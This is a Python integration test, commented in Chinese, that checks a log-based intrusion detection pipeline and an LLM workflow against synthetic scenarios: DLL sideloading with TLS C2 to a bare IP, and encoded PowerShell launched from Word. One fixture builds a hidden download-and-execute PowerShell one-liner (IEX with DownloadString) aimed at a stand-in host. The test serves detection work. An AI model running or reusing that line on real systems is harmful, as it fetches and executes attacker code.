"""C3-1 真实 glm-5.3-flash 集成测试（脱离 A1—A3 的纯通用盲测场景）。

验证：
1. 完整阶段 1 建库 -> 阶段 2 C3-1 规则（含 HijackLibs / DLL 侧载 / 无 SNI TLS+自签名证书 / 静态命令解码降噪）
   -> 阶段 2—4 真实 glm-5.3-flash 工作流 -> 严格两字段 predict.json 导出。
2. 常规企业噪声（编码的只读 Get-HotFix、Defender 自身置 0、svchost 0x1010）被规则层静默抑制且不进入最终导出；
   真实 DLL 侧载 + 裸 IP 自签名 TLS C2 链条以及恶意解码 PowerShell 被真实 LLM 精准识别导出。
"""

from __future__ import annotations

import base64
import json
import os
from pathlib import Path

import pytest

from scoring.score_predictions_v2 import parse_prediction
from submission_agent.provenance.agents.model_client import ModelClient, has_required_model
from submission_agent.provenance.budget import BudgetManager
from submission_agent.provenance.config import AppConfig
from submission_agent.provenance.detection.engine import run_rule_detection
from submission_agent.provenance.detection.features import compute_edge_features
from submission_agent.provenance.storage.builder import build_scenario_db
from submission_agent.provenance.storage.run_store import RunStore
from submission_agent.provenance.workflow import run_scenario_workflow
from submission_agent.runner import validate_prediction


def _live_llm_ready() -> bool:
    return bool(
        os.environ.get("OPENAI_BASE_URL", "").strip()
        and os.environ.get("OPENAI_API_KEY", "").strip()
        and has_required_model()
    )


def _ps_b64(script: str) -> str:
    return base64.b64encode(script.encode("utf-16le")).decode("ascii")


@pytest.mark.skipif(not _live_llm_ready(), reason="需要通过 scripts/with_env.sh 注入真实 glm-5.3-flash 环境变量")
def test_live_glm53_flash_c31_sideload_and_tls_c2_with_noise_suppression(tmp_path: Path) -> None:
    """盲测场景 BLIND-C31-SL：混入真实企业噪声与 DLL 侧载+无 SNI 裸 IP 证书 C2 链，验证真实 LLM 全链路精准输出。"""
    sc_dir = tmp_path / "BLIND-C31-SL"
    host_dir = sc_dir / "data" / "wks-claire.corp"
    zeek_dir = sc_dir / "data" / "zeek"
    host_dir.mkdir(parents=True)
    zeek_dir.mkdir(parents=True)

    benign_ps = _ps_b64("Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 20")

    # 原始 ECAR 日志：包含 3 条典型企业噪声（编码只读 PS、Defender 自身刷键、svchost 0x1010）+ 3 条真实攻击链（Downloads 启动 -> version.dll 侧载 -> 外联 C2）
    ecar_records = [
        # 良性噪声 1：编码只读 Get-HotFix
        {
            "id": "e-fp-1",
            "hostname": "wks-claire.corp",
            "timestamp_ms": 1742000001000,
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "proc-exp",
            "objectID": "proc-ps-benign",
            "pid": 3101,
            "ppid": 1000,
            "principal": "CORP\\claire",
            "properties": {
                "parent_image_path": "C:\\Windows\\explorer.exe",
                "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": f"powershell.exe -NoProfile -EncodedCommand {benign_ps}",
            },
        },
        # 良性噪声 2：Defender 自身将 DisableRealtimeMonitoring 置 0（启用防护）
        {
            "id": "e-fp-2",
            "hostname": "wks-claire.corp",
            "timestamp_ms": 1742000002000,
            "object": "REGISTRY",
            "action": "MODIFY",
            "actorID": "proc-def",
            "objectID": "reg-def-rt",
            "pid": 2200,
            "principal": "NT AUTHORITY\\SYSTEM",
            "properties": {
                "image_path": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24010\\MsMpEng.exe",
                "registry_key": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring",
                "registry_value": "DWORD (0x00000000)",
            },
        },
        # 良性噪声 3：svchost 以 0x1010 只读打开 lsass
        {
            "id": "e-fp-3",
            "hostname": "wks-claire.corp",
            "timestamp_ms": 1742000003000,
            "object": "PROCESS",
            "action": "OPEN",
            "actorID": "proc-svchost",
            "objectID": "proc-lsass",
            "pid": 880,
            "principal": "NT AUTHORITY\\SYSTEM",
            "properties": {
                "image_path": "C:\\Windows\\System32\\svchost.exe",
                "target_process_uuid": "proc-lsass",
                "target_pid": 620,
                "target_image_path": "C:\\Windows\\System32\\lsass.exe",
                "granted_access": "0x1010",
            },
        },
        # 真实攻击 1：从 Downloads 子目录启动可疑载荷
        {
            "id": "e-atk-1",
            "hostname": "wks-claire.corp",
            "timestamp_ms": 1742000100000,
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "proc-exp",
            "objectID": "proc-viewer",
            "pid": 5501,
            "ppid": 1000,
            "principal": "CORP\\claire",
            "properties": {
                "parent_image_path": "C:\\Windows\\explorer.exe",
                "image_path": "C:\\Users\\claire\\Downloads\\invoice_pack\\viewer.exe",
                "command_line": "C:\\Users\\claire\\Downloads\\invoice_pack\\viewer.exe",
            },
        },
        # 真实攻击 2：侧加载非系统路径未签名 version.dll（命中 HijackLibs + DLL 侧载 + 未签名）
        {
            "id": "e-atk-2",
            "hostname": "wks-claire.corp",
            "timestamp_ms": 1742000101000,
            "object": "MODULE",
            "action": "LOAD",
            "actorID": "proc-viewer",
            "objectID": "mod-ver-dll",
            "pid": 5501,
            "principal": "CORP\\claire",
            "properties": {
                "image_path": "C:\\Users\\claire\\Downloads\\invoice_pack\\viewer.exe",
                "file_path": "C:\\Users\\claire\\Downloads\\invoice_pack\\version.dll",
                "signed": "false",
                "signature_status": "Unsigned",
            },
        },
        # 真实攻击 3：同一进程向公网裸 IP 非标端口发起出站连接
        {
            "id": "e-atk-3",
            "hostname": "wks-claire.corp",
            "timestamp_ms": 1742000105000,
            "object": "FLOW",
            "action": "CONNECT",
            "actorID": "proc-viewer",
            "objectID": "flow-c2-host",
            "pid": 5501,
            "principal": "CORP\\claire",
            "properties": {
                "image_path": "C:\\Users\\claire\\Downloads\\invoice_pack\\viewer.exe",
                "src_ip": "10.30.1.25",
                "src_port": 52400,
                "dst_ip": "198.51.100.88",
                "dst_port": 8443,
                "protocol": "tcp",
                "direction": "outbound",
            },
        },
    ]
    (host_dir / "ecar.json").write_text(
        "\n".join(json.dumps(r) for r in ecar_records) + "\n", encoding="utf-8"
    )

    # Zeek SSL + X509：无 SNI TLS 握手 + 裸 IP 自签名叶证书（触发 pattern_tls_no_sni_anomalous_cert）
    (zeek_dir / "ssl.json").write_text(
        json.dumps(
            {
                "ts": 1742000105.2,
                "uid": "CslBlind01",
                "id.orig_h": "10.30.1.25",
                "id.orig_p": 52400,
                "id.resp_h": "198.51.100.88",
                "id.resp_p": 8443,
                "version": "TLSv12",
                "cipher": "TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384",
                "established": True,
                "cert_chain_fuids": ["F_BLIND_C2_CERT"],
            }
        )
        + "\n",
        encoding="utf-8",
    )
    (zeek_dir / "x509.json").write_text(
        json.dumps(
            {
                "ts": 1742000105.25,
                "id": "F_BLIND_C2_CERT",
                "fingerprint": "cccccccccccccccccccccccccccccccccccccccc",
                "certificate.subject": "CN=198.51.100.88",
                "certificate.issuer": "CN=198.51.100.88",
                "certificate.serial": "01020304",
            }
        )
        + "\n",
        encoding="utf-8",
    )

    idx_doc = {
        "pr-c31-fp-01": {"filepath": "data/wks-claire.corp/ecar.json", "linenumber": 1},
        "pr-c31-fp-02": {"filepath": "data/wks-claire.corp/ecar.json", "linenumber": 2},
        "pr-c31-fp-03": {"filepath": "data/wks-claire.corp/ecar.json", "linenumber": 3},
        "pr-c31-atk-01": {"filepath": "data/wks-claire.corp/ecar.json", "linenumber": 4},
        "pr-c31-atk-02": {"filepath": "data/wks-claire.corp/ecar.json", "linenumber": 5},
        "pr-c31-atk-03": {"filepath": "data/wks-claire.corp/ecar.json", "linenumber": 6},
        "pr-c31-atk-04": {"filepath": "data/zeek/ssl.json", "linenumber": 1},
        "pr-c31-atk-05": {"filepath": "data/zeek/x509.json", "linenumber": 1},
    }
    (sc_dir / "Label_Index.json").write_text(json.dumps(idx_doc, indent=2), encoding="utf-8")

    # 1. 阶段 1 建库 + 阶段 2 C3-1 规则与特征
    build_dir = tmp_path / "build"
    brep = build_scenario_db(sc_dir, build_dir, enable_fts5=False, run_benchmark=False)
    assert brep.status == "PUBLISHED"
    db_path = build_dir / "provenance.sqlite"

    hits, rrep = run_rule_detection(db_path, feature_version="v3", persist=True)
    hit_rule_ids = {h.rule_id for h in hits}
    hit_pids = {pid for h in hits for pid in h.evidence_physical_ids}
    # 3 条企业噪声均不得触发任何规则
    assert "pr-c31-fp-01" not in hit_pids
    assert "pr-c31-fp-02" not in hit_pids
    assert "pr-c31-fp-03" not in hit_pids
    # 真实攻击链核心规则全部精准命中
    assert "kb_hijacklibs_dll_sideload" in hit_rule_ids
    assert "file_dll_sideloading_nonstandard_dir" in hit_rule_ids
    assert "pattern_tls_no_sni_anomalous_cert" in hit_rule_ids
    assert "exec_from_writable_temp_dir" in hit_rule_ids

    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=0)

    # 2. 真实 glm-5.3-flash 端到端工作流与严格导出
    cfg = AppConfig()
    cfg.model.timeout_seconds = 60.0
    cfg.audit.max_feedback_rounds = 1
    budget = BudgetManager(cfg.budget, cfg.model, run_id="live_c31_sl")
    client = ModelClient.from_env(cfg.model, budget, use_mock=False)
    assert client.is_available, f"模型不可用: {client.unavailable_reason}"

    pred_out = tmp_path / "answers" / "BLIND-C31-SL" / "predict.json"
    run_db = tmp_path / "wf" / "run.sqlite"
    final_state = run_scenario_workflow(
        db_path,
        run_db,
        tmp_path / "wf" / "checkpoints.sqlite",
        model_client=client,
        run_id="live-c31-sl-01",
        config=cfg,
        max_seed_candidates=8,
        max_trace_steps=6,
        remaining_calls=14,
        prediction_output_path=pred_out,
        valid_physical_ids=set(idx_doc.keys()),
    )
    pred_doc = json.loads(pred_out.read_text(encoding="utf-8"))
    print("LIVE_C31_SL_RULES:", sorted(hit_rule_ids))
    print("LIVE_C31_SL_PRED:", json.dumps(pred_doc, ensure_ascii=False))
    print("LIVE_C31_SL_STATS:", json.dumps(final_state.get("stats"), ensure_ascii=False))

    assert final_state["phase"] == "export_prediction"
    validate_prediction(pred_doc, valid_ids=set(idx_doc.keys()))
    parse_prediction(pred_doc, ta_evidence_limit=3)
    assert final_state["stats"]["usage_complete"] is True
    assert final_state["stats"]["total_model_calls"] >= 2

    exported_pids = set(pred_doc["physical_id_set"])
    # 至少捕获真实侧载/C2 攻击证据，且绝不误报 3 条良性企业背景噪声
    atk_pids = {"pr-c31-atk-01", "pr-c31-atk-02", "pr-c31-atk-03", "pr-c31-atk-04", "pr-c31-atk-05"}
    fp_pids = {"pr-c31-fp-01", "pr-c31-fp-02", "pr-c31-fp-03"}
    assert len(exported_pids & atk_pids) >= 2, f"期望至少导出 2 条真实攻击证据，实际: {exported_pids}"
    assert exported_pids.isdisjoint(fp_pids), f"良性噪声不应进入最终导出，实际: {exported_pids & fp_pids}"

    with RunStore(run_db) as store:
        run_row = store.get_run("live-c31-sl-01")
        assert run_row is not None
        assert int(run_row["budget"]["total_model_calls"]) == budget.get_scenario_ledger("BLIND-C31-SL").model_calls


@pytest.mark.skipif(not _live_llm_ready(), reason="需要通过 scripts/with_env.sh 注入真实 glm-5.3-flash 环境变量")
def test_live_glm53_flash_c31_decoded_powershell_benign_vs_malicious(tmp_path: Path) -> None:
    """盲测场景 BLIND-C31-PS：验证静态解码后的 decoded_command_line 帮助真实 glm-5.3-flash 精准区分良性编码查询与恶意下载执行。"""
    sc_dir = tmp_path / "BLIND-C31-PS"
    host_dir = sc_dir / "data" / "srv-ops.corp"
    host_dir.mkdir(parents=True)

    benign_enc = _ps_b64("Get-EventLog -LogName Application -Newest 20 | Select-Object TimeGenerated,Source")
    mal_enc = _ps_b64("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.99/stager.ps1')")

    ecar_records = [
        # 良性编码查询
        {
            "id": "e-ps-benign",
            "hostname": "srv-ops.corp",
            "timestamp_ms": 1742001000000,
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "proc-exp",
            "objectID": "proc-ps-ok",
            "pid": 4101,
            "ppid": 1000,
            "principal": "CORP\\ops",
            "properties": {
                "parent_image_path": "C:\\Windows\\explorer.exe",
                "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": f"powershell.exe -EncodedCommand {benign_enc}",
            },
        },
        # 恶意编码下载执行 + 落地脚本
        {
            "id": "e-ps-mal",
            "hostname": "srv-ops.corp",
            "timestamp_ms": 1742001020000,
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "proc-word",
            "objectID": "proc-ps-evil",
            "pid": 4102,
            "ppid": 3999,
            "principal": "CORP\\ops",
            "properties": {
                "parent_image_path": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
                "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": f"powershell.exe -WindowStyle Hidden -EncodedCommand {mal_enc}",
            },
        },
        {
            "id": "e-ps-drop",
            "hostname": "srv-ops.corp",
            "timestamp_ms": 1742001025000,
            "object": "FILE",
            "action": "CREATE",
            "actorID": "proc-ps-evil",
            "objectID": "file-stager",
            "pid": 4102,
            "principal": "CORP\\ops",
            "properties": {
                "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "file_path": "C:\\Users\\Public\\stager.ps1",
            },
        },
    ]
    (host_dir / "ecar.json").write_text(
        "\n".join(json.dumps(r) for r in ecar_records) + "\n", encoding="utf-8"
    )
    idx_doc = {
        "pr-c31-ps-benign": {"filepath": "data/srv-ops.corp/ecar.json", "linenumber": 1},
        "pr-c31-ps-mal": {"filepath": "data/srv-ops.corp/ecar.json", "linenumber": 2},
        "pr-c31-ps-drop": {"filepath": "data/srv-ops.corp/ecar.json", "linenumber": 3},
    }
    (sc_dir / "Label_Index.json").write_text(json.dumps(idx_doc, indent=2), encoding="utf-8")

    build_dir = tmp_path / "build"
    brep = build_scenario_db(sc_dir, build_dir, enable_fts5=False, run_benchmark=False)
    assert brep.status == "PUBLISHED"
    db_path = build_dir / "provenance.sqlite"

    hits, _ = run_rule_detection(db_path, feature_version="v3", persist=True)
    hit_pids = {pid for h in hits for pid in h.evidence_physical_ids}
    assert "pr-c31-ps-benign" not in hit_pids
    assert "pr-c31-ps-mal" in hit_pids
    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=0)

    cfg = AppConfig()
    cfg.model.timeout_seconds = 60.0
    cfg.audit.max_feedback_rounds = 1
    budget = BudgetManager(cfg.budget, cfg.model, run_id="live_c31_ps")
    client = ModelClient.from_env(cfg.model, budget, use_mock=False)
    assert client.is_available, f"模型不可用: {client.unavailable_reason}"

    pred_out = tmp_path / "answers" / "BLIND-C31-PS" / "predict.json"
    run_db = tmp_path / "wf" / "run.sqlite"
    final_state = run_scenario_workflow(
        db_path,
        run_db,
        tmp_path / "wf" / "checkpoints.sqlite",
        model_client=client,
        run_id="live-c31-ps-01",
        config=cfg,
        max_seed_candidates=6,
        max_trace_steps=4,
        remaining_calls=12,
        prediction_output_path=pred_out,
        valid_physical_ids=set(idx_doc.keys()),
    )
    pred_doc = json.loads(pred_out.read_text(encoding="utf-8"))
    print("LIVE_C31_PS_PRED:", json.dumps(pred_doc, ensure_ascii=False))
    print("LIVE_C31_PS_STATS:", json.dumps(final_state.get("stats"), ensure_ascii=False))

    assert final_state["phase"] == "export_prediction"
    validate_prediction(pred_doc, valid_ids=set(idx_doc.keys()))
    parse_prediction(pred_doc, ta_evidence_limit=3)
    assert final_state["stats"]["usage_complete"] is True
    exported = set(pred_doc["physical_id_set"])
    assert "pr-c31-ps-mal" in exported, f"恶意解码 PowerShell 必须被导出，实际: {exported}"
    assert "pr-c31-ps-benign" not in exported, f"良性只读编码查询不得进入导出，实际: {exported}"
